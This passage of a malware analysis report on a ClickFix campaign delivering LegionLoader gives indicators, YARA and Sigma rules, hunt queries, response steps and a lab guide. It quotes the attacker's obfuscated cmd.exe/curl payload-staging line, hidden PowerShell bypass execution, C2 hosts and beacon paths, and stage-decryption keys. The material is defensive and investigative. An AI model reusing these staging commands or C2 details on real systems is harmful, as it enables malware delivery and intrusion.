| `51.79.84[.]18` (`edge1.framextv[.]app`), `57.129.186[.]224` (`edge2.framextv[.]app`) | Non-Cloudflare OVH origin/edge hosts via Certspotter CT logs | [THREAT INTEL ENRICHMENT] | Medium |
| `d7oc8z3lu6svo.cloudfront[.]net`, `werefilledwit[.]org`, `dyetcannotc[.]org`, `onsukultinpoint[.]org`, `ukankingwithea[.]com`, `ghabovethec[.]info` | Ad-Maven malvertising TDS / fingerprinting domains | [OBSERVED] | Medium (Shared Ad-Tech) |
| `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Vivaldi/5.3.2679.68` | Hardcoded Stage-6 LegionLoader WinHTTP User-Agent | [OBSERVED] | **High** (with `POST /nfront.php`) |

### 11.3 Process, Script, Registry, Persistence, Memory & Behavioral Indicators

- **Process Indicators ([OBSERVED]):**
  - `cmd.exe /c set "__VS_WIN_64BIT=true"& set s=rl& set w=cu& cd %tmp%&& call %w%%s% -sLo %tmp%\tak.txt 1578783670/58?h2p4ME&& ...`
  - `curl.exe -sLo C:\Users\<user>\AppData\Local\Temp\tak.txt 1578783670/58?h2p4ME`
  - `powershell.exe -w h -nop -ep bypass -File J68.ps1` spawning `csc.exe /noconfig /fullpaths @"...\Temp\<8char>.cmdline"` -> `cvtres.exe`.
- **Script & Cryptographic Indicators ([OBSERVED]):**
  - JS XOR redirect key `uWv8jXtaPqA5NJDddE38`; PowerShell function `Oaiajfwnvn`, C# class `KF4771`, WPF decoy title `CloudTrust Auth` (`#F38020`); Stage-2 AES-256-CBC key `ugb+FsJPyDLspYq+5ej6nRU9EUNuv48Up14FNcrseWE=`; Stage-3 XTEA key `dc1e54ccf5b840a5279c625c67a14fe0`; Stage-5 AES-256-CBC key `524de37888f5008f5beb0219229d64681e0d0ce8040c35ac6ca3afa6a1900449`.
- **Registry & Persistence Indicators:**
  - **[OBSERVED Anti-VM Query]:** `HKLM\System\CurrentControlSet\Enum\PCI\VEN_15AD&DEV_0405&SUBSYS_040515AD&REV_00\...\HardwareID`.
  - **[STATIC CAPABILITY]:** `HKCU`/`HKLM` `RunOnce` persistence target string inside Stage-6.
- **Memory & Behavioral Indicators ([OBSERVED]):**
  - Terminated `csc.exe` (child of hidden `powershell.exe`) and `cvtres.exe` recoverable via Volatility 3 `windows.psscan`.
  - Unbacked RWX memory allocation (`VirtualAlloc`/`VirtualProtect 0x40`) inside `powershell.exe` followed by raw-IP HTTP download of `.bba` payload and Threadpool `jmp rdx` trampoline execution.

---

## 12. Detection Opportunities (Validated & Ready for Deployment)

All detection artifacts are stored in `<CASE_DIR>/reports/` and have been verified against captured lab telemetry and unpacked samples.

### 12.1 YARA Rules — Verified 6/6 True Positives, 0 False Positives
File: [clickfix_legionloader.yar](./clickfix_legionloader.yar)

| YARA Rule Name | Target Stage | Live Verification Result (`yara` CLI) |
| :--- | :--- | :--- |
| `ClickFix_Stage1_DictionaryNibble_PowerShell` | `J68.ps1` | **MATCH** (0 false matches on other stages) |
| `ClickFix_Stage2_CloudTrust_WPF_Decoy_ShellcodeLoader` | `stage2_decoded.ps1` & `stage2_fully_deobfuscated.ps1` | **MATCH** (0 false matches on other stages) |
| `ClickFix_Stage3_XTEA_PIC_ReflectiveLoader` | `stage3_decrypted.bin` | **MATCH** (0 false matches on other stages) |
| `ClickFix_Stage4_Threadpool_StateMachine_Crypter` | `stage4_unpacked.exe` | **MATCH** (0 false matches on other stages) |
| `ClickFix_Stage5_AntiVM_AES256_ByteReverse_Shellcode` | `stage5_rdx_0x24b85d60000_entryOff_0x0.bin` | **MATCH** (0 false matches on other stages) |
| `Malware_LegionLoader_Satacom_Stage6_PE64` | `stage6_final_malware.exe` | **MATCH** (0 false matches on other stages) |

### 12.2 Sigma Rules (SIEM-Agnostic)
File: [sigma_clickfix_legionloader.yml](./sigma_clickfix_legionloader.yml) — 4 production rules:
1. `ClickFix Obfuscated CMD Curl Staging with Decimal IP Address` (`process_creation`, Level: **Critical**) — detects `cmd.exe` `set` + `call %` + `for /f` AND `curl.exe` with `-sLo`/`-Lo` targeting 9-10 digit decimal IPs.
2. `ClickFix PowerShell Hidden Execution from Temp Directory with Dictionary Obfuscation or WPF Decoy` (`ps_script` EID 4104, Level: **Critical**) — detects `CreateDelegate([Func[string, scriptblock]])` + `-shl`/`-bor` OR WPF `#F38020` + AES + `VirtualAlloc`/`CreateThread`.
3. `PowerShell Dynamic Add-Type C# Compilation (csc.exe) Following Temp Script Execution` (`process_creation`, Level: **High**) — detects hidden `-ep bypass` PowerShell spawning `csc.exe`.
4. `LegionLoader (Satacom) Hardcoded Vivaldi User-Agent and /nfront.php C2 Beacon` (`proxy`, Level: **Critical**) — correlates hardcoded `Vivaldi/5.3.2679.68` UA with `POST /nfront.php` (or `/nback.php`) and high-confidence TDS/C2 domains.

### 12.3 CrowdStrike Falcon LogScale CQL & Custom IOAs
File: [crowdstrike_hunt_queries.txt](./crowdstrike_hunt_queries.txt) — 5 ready-to-run LogScale CQL queries covering:
1. `ProcessRollup2` ClickFix `cmd.exe` -> `curl.exe` (decimal IP) -> hidden `powershell.exe` chain.
2. `ProcessRollup2` + `NetworkConnectIP4` correlating `powershell.exe -> csc.exe` with outbound raw-IP HTTP.
3. `DnsRequest` fleet-wide retrospective hunt across all ClickFix TDS and LegionLoader C2 domains.
4. `NetworkConnectIP4` hunt for `45.155.69[.]216` and `94.26.83[.]182`.
5. `ProcessRollup2` hunt for LegionLoader hollowing/proxy targets (`RuntimeBroker.exe`, `explorer.exe`, `ilasm.exe`, `csc.exe`, `msiexec.exe`) spawned by scripting interpreters.

### 12.4 False Positives, Tuning & Validation Guidance
- **Decimal IP `curl.exe` (`\b[0-9]{9,10}/`):** Near-zero false positives in enterprise environments; exclude only validated internal monitoring scripts if present.
- **Hidden PowerShell -> `csc.exe`:** Some RMM/SCCM/Intune scripts legitimately use `Add-Type`. Tune by excluding signed vendor script paths or requiring `%TEMP%\*.ps1` parent execution or absence of Microsoft digital signatures.
- **Vivaldi `5.3.2679.68` UA:** Released in June 2022 and severely outdated; always pair with `POST /nfront.php` or non-browser process context (`WinHTTP`) to keep false positives at zero.
- **Recommended Telemetry Baselines:** Enforce Sysmon EIDs `1, 3, 7, 11, 22`, Windows Security `4688` (with command lines), and PowerShell Script Block Logging `4104` across all workstations.

---

## 13. Recommendations and Mitigations (NIST SP 800-61 Rev. 3, SANS PICERL, MITRE D3FEND & CIS Controls v8)

### 13.1 Immediate Incident Response Actions (NIST SP 800-61 Rev. 3 / SANS PICERL)

| IR Phase | Priority Action |
| :--- | :--- |
| **Identification** | Run the 5 CrowdStrike CQL queries ([crowdstrike_hunt_queries.txt](./crowdstrike_hunt_queries.txt)) across the last 30 days to identify any other host that resolved `framextv[.]app`, `otakumediaconsult[.]bond`, `goldeneggnovato[.]com`, or executed decimal-IP `curl.exe`. |
| **Containment** | Network-contain any host exhibiting `powershell.exe -w h -nop -ep bypass -File *.ps1` from `%TEMP%` or outbound connections to `94.26.83[.]182` / `45.155.69[.]216`. Block all High-Confidence domains/IPs at DNS RPZ, Secure Web Gateway (SWG), and perimeter firewall. |
| **Eradication** | Because LegionLoader delivers credential/cookie stealers on non-VM endpoints, **revoke all active browser sessions/OAuth tokens** (Entra ID / Okta / Google Workspace), reset user passwords, inspect `HKCU`/`HKLM\...\RunOnce`, scheduled tasks, and `%TEMP%`/`%APPDATA%` for dropped `.msi`/`.exe` payloads, and reimage confirmed bare-metal infections. |
| **Recovery & Lessons Learned** | Validate endpoint telemetry (PowerShell EID 4104 + CrowdStrike Custom IOA blocking `Win+R` `cmd.exe`/`powershell.exe` abuse), and conduct targeted user awareness training specifically demonstrating fake Cloudflare ClickFix `Win+R` social engineering. |

### 13.2 Defensive Countermeasure Architecture (MITRE D3FEND & CIS Controls v8)

| Control Objective | Concrete Technical Mitigation | MITRE D3FEND ID | CIS Controls v8 (IG) |
| :--- | :--- | :--- | :--- |
| **Eliminate ClickFix `Win+R` Execution Vector** | Disable the Windows Run dialog (`HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\NoRun = 1`) via GPO/Intune for non-IT/standard user personas. | `D3-EAL` (Execution Isolation / Application Restrictions) | CIS 2.5 / 4.1 (IG1/IG2) |
| **Restrict Script & LOLBin Abuse** | Enable **PowerShell Constrained Language Mode (CLM)** via WDAC/AppLocker (blocks `Add-Type` P/Invoke and `CreateDelegate` reflection); deploy CrowdStrike Custom IOA blocking `explorer.exe -> cmd.exe/powershell.exe` containing `curl` + `%tmp%` or `-ep bypass`. | `D3-SPP` (Script Execution Analysis) / `D3-PSA` (Process Spawn Analysis) | CIS 2.7 / 10.5 (IG2/IG3) |
| **Block Malvertising & Newly Registered / High-Risk TLDs** | Enforce enterprise DNS/SWG blocking of pirate streaming categories (`framextv[.]app`), Ad-Maven popunder domains, Newly Registered Domains (< 30 days), and high-abuse TLDs (`.bond`, `.pics`, `.online`) unless explicitly allowlisted; deploy managed browser ad-blocking (uBlock Origin via Chrome Enterprise Policy). | `D3-DNSDL` (DNS Denylisting) / `D3-UDL` (URL Denylisting) | CIS 9.2 / 9.3 (IG1/IG2) |
| **Block Raw/Decimal IP Egress** | Alert or block outbound HTTP/HTTPS connections from user-context `curl.exe` and `powershell.exe` directly to raw public IPv4 addresses without DNS resolution (`94.26.83[.]182`). | `D3-OTF` (Outbound Traffic Filtering) | CIS 9.2 / 13.4 (IG2) |
| **Deep Script & Memory Visibility** | Enforce PowerShell Script Block Logging (EID 4104), Module Logging (EID 4103), Security 4688 command-line logging, and CrowdStrike Prevention Policy settings for Script-Based Execution Monitoring, AMSI inspection, and Suspicious Process Injection/Hollowing. | `D3-SBA` (Script Block Analysis) / `D3-SDM` (System Daemon Monitoring) | CIS 8.2 / 8.5 / 10.1 (IG1/IG2) |

---

## 14. Evidence Appendix

### 14.1 ISO/IEC 27037 Chain-of-Custody & Artifact Inventory
All evidence files are preserved under `<CASE_DIR>/` with cryptographic hashes recorded in [SHA256SUMS.txt](./SHA256SUMS.txt) and raw archives in `evidence/` locked read-only (`chmod a-w`):

| Category | Key Files |
| :--- | :--- |
| **Phase 1 Audit & Hardening** | [phase1_readiness_audit.txt](./phase1_readiness_audit.txt), [phase1_telemetry_hardening.txt](./phase1_telemetry_hardening.txt), `<CASE_DIR>/scripts/flare.vmx.pre_hardening.bak` |
| **Phase 2 Lure & Browser Capture** | `<CASE_DIR>/evidence/phase2_dns_whois.txt`, `<CASE_DIR>/evidence/phase2_ip_whois.txt`, `<CASE_DIR>/extracted/phase2_real/phase2_real/chrome_history.sqlite`, `<CASE_DIR>/extracted/phase2_real/phase2_real/01_home_loaded.png`, `<CASE_DIR>/extracted/phase2_real/phase2_real/02_after_click1_watchnow.png`, `<CASE_DIR>/extracted/phase2_real/phase2_real/03_after_click2_center.png` |
| **Phase 3 Unpacked Stages & Static Tooling** | `<CASE_DIR>/extracted/stage1_samples/stage2_fully_deobfuscated.ps1`, `<CASE_DIR>/scripts/dump_stage5_bp.py`, [stage6_diec_capa_floss.txt](./stage6_diec_capa_floss.txt), [stage6_floss.txt](./stage6_floss.txt) |
| **Phase 5 Dynamic & Memory Forensics** | `<CASE_DIR>/dynamic/screenshots/T12_post_gui.png`, `<CASE_DIR>/dynamic/stage6_extracted/fakenet_out/http_post_20261219_182516.txt`, `<CASE_DIR>/forensics/vol3_psscan_run1.txt`, `<CASE_DIR>/forensics/vol3_cmdline_run1.txt`, `<CASE_DIR>/forensics/vol3_psscan_stage6.txt`, `<CASE_DIR>/forensics/vol3_netscan_stage6.txt` |
| **Phase 7 Detection Engineering** | [clickfix_legionloader.yar](./clickfix_legionloader.yar), [sigma_clickfix_legionloader.yml](./sigma_clickfix_legionloader.yml), [crowdstrike_hunt_queries.txt](./crowdstrike_hunt_queries.txt) |

### 14.2 Standalone Cryptographic Unpacking Reference (Reproducibility)
Every static decryption transformation documented in Section 6 is 100% deterministic and reproducible offline with Python (`cryptography` / `struct`):
1. **Stage-2 -> Stage-3 (`trjtr.bba` -> `stage3_decrypted.bin`):** AES-256-CBC, Key = `base64.b64decode("ugb+FsJPyDLspYq+5ej6nRU9EUNuv48Up14FNcrseWE=")`, IV = `raw[:16]`, Ciphertext = `raw[16:]`, PKCS7 unpad.
2. **Stage-3 -> Stage-4 (`stage3_decrypted.bin` -> `stage4_unpacked.exe`):** 32-round XTEA (`delta = 0x9E3779B9`), 128-bit little-endian key at `raw[0x8d:0x9d]`, encrypted payload `raw[0xe50 : 0xe50 + 0x7f0400]`.
3. **Stage-4 -> Stage-5:** Breakpoint `base + 0x4cb70` (`jmp rdx`) via `<CASE_DIR>/scripts/dump_stage5_bp.py` and dump 569,344 bytes at `rdx`.
4. **Stage-5 -> Stage-6 (`stage5_rdx_*.bin` -> `stage6_final_malware.exe`):** AES-256-CBC, Key = `bytes.fromhex("524de37888f5008f5beb0219229d64681e0d0ce8040c35ac6ca3afa6a1900449")`, IV = `bytes.fromhex("534b1ca244ffd0b202e8c58a985182e7")`, Ciphertext = `raw[0x4d : 0x4d + 0x7a410]`, PKCS7 unpad, then full byte reversal (`decrypted[::-1]`).

### 14.3 Reusable FLARE-VM Lab Guide
To safely re-run or test new ClickFix variants in this lab:
1. Ensure VMware is stopped (`pgrep vmware-vmx` empty) and revert to isolated snapshot:
   ```bash
   vmrun -T ws revertToSnapshot <HOME>/flare/flare.vmx clickfix-isolated-ready
   vmrun -T ws start <HOME>/flare/flare.vmx nogui
   ```
2. Stage monitors (`FakeNet-NG`, `Procmon64`, `dumpcap`) via non-interactive elevated `vmrun` (`-gu ft -gp <lab_password>`) and execute victim payloads strictly via `-interactive` so UAC does not interfere with collectors.
3. Acquire a live VMware snapshot (`vmrun snapshot ...`) while payloads are resident in memory to extract `.vmem` for Volatility 3 analysis, then power off cleanly (`Stop-Computer -Force`) and verify zero lingering `vmware-vmx` processes or `.lck` directories.
